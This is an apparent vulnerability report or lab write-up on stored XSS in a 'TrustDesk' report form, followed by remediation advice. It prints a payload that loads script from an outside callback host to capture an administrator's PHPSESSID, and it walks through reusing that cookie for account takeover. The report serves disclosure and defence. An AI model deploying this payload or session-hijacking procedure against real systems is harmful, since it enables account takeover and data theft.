## Title
Stored XSS in TrustDesk Submit Report Form Leads to Admin Session Hijacking and Account Takeover

## OWASP - Vulnerability
OWASP Top 10 2025 - A05 Injection

## Description
A Stored Cross-Site Scripting (`XSS`) vulnerability exists in the Submit Report form at `https://trustdesk.pwnedbox.site/`. User input submitted to the `Title and Desc` fields is stored and rendered in the admin panel without context-aware output encoding. An unauthenticated attacker can submit an external script payload that fires when an administrator views the enquiry, capturing the admin's `PHPSESSID` and allowing full admin account takeover.

## Vulnerable Endpoint
`https://trustdesk.pwnedbox.site/`

## Payload Used
```
  '"><script src=https://xss.report/c/cybrnoob></script>
```
## POC / Steps to Reproduce
1. Interact with the interface at `https://trustdesk.pwnedbox.site/` and submit the payloads at the `Submit Report` form as seen below.
    <img width="1920" height="1080" alt="SCR-20261130-rhiu" src="https://github.com/user-attachments/assets/d9e84fc7-77d0-44dc-8247-2b3de978851f" />

2. Login to the admin panel to view the submitted enquiry and see if the payload is reflected in the source code.
  - Here it can be seen that it reflects in two input boxes - `Title` and `Desc`.
    <img width="1920" height="1080" alt="SCR-20261130-rhpo" src="https://github.com/user-attachments/assets/ad567e80-af03-49fd-8bfe-42f22af01b91" />
    <img width="1920" height="1080" alt="SCR-20261130-rhre" src="https://github.com/user-attachments/assets/0eefc1dd-19ca-4789-99cb-0b629bbd7dba" />
    <img width="1920" height="1080" alt="SCR-20261130-rhsl" src="https://github.com/user-attachments/assets/18e316e0-8518-40af-96fc-b05795cf8a58" />

3. The payload includes a callback to the attacker controlled domain wherein the captured session content will be displayed.
    <img width="1920" height="1080" alt="SCR-20261130-rhuy" src="https://github.com/user-attachments/assets/b8fb99dd-64a6-48a9-bc72-2eaaa574dac0" />

4. Using the `PHPSESSID` captured at the attacker controlled domain, try to login to the admin panel.
  - Here we open an incognito window and successfully login to the admin account using the captured cookie.
    <img width="1920" height="1080" alt="SCR-20261130-riaw" src="https://github.com/user-attachments/assets/f565ce33-fd6e-468f-a260-aea8f3b02a03" />
    <img width="1920" height="1080" alt="SCR-20261130-ridf" src="https://github.com/user-attachments/assets/9e6f85ea-892a-450b-b4e4-a12b149f9f35" />

5. With the captured admin session, the attacker has full administrative access to the application, including viewing, modifying, or exfiltrating all stored content and any other data available to the admin role.

## Impact / Risk
1. An attacker can steal session cookies and impersonate any user who views the stored content.
2. Malicious script can display fake login forms, steal credentials, or perform administrative actions in the CMS origin.
3. The script can redirect users, alter page content, or perform actions on their behalf.

## Recommendation
1. Never trust any user input. Treat all parameters as untrusted.
2. Sanitize the input and remove HTML tags server-side instead of relying on a case-sensitive blocklist.
3. Apply context-aware HTML encoding on output so reflected input is rendered as text and never as executable markup.
4. For inline scripts, use JSON encoding plus HTML-safe escaping of <, >, &, ', and ".
5. Set the PHPSESSID cookie with HttpOnly, Secure, and SameSite=Strict/Lax so it cannot be read via JavaScript.
6. Use a vetted encoding library, add a restrictive Content Security Policy, and set HttpOnly and SameSite on session cookies as defense in depth.
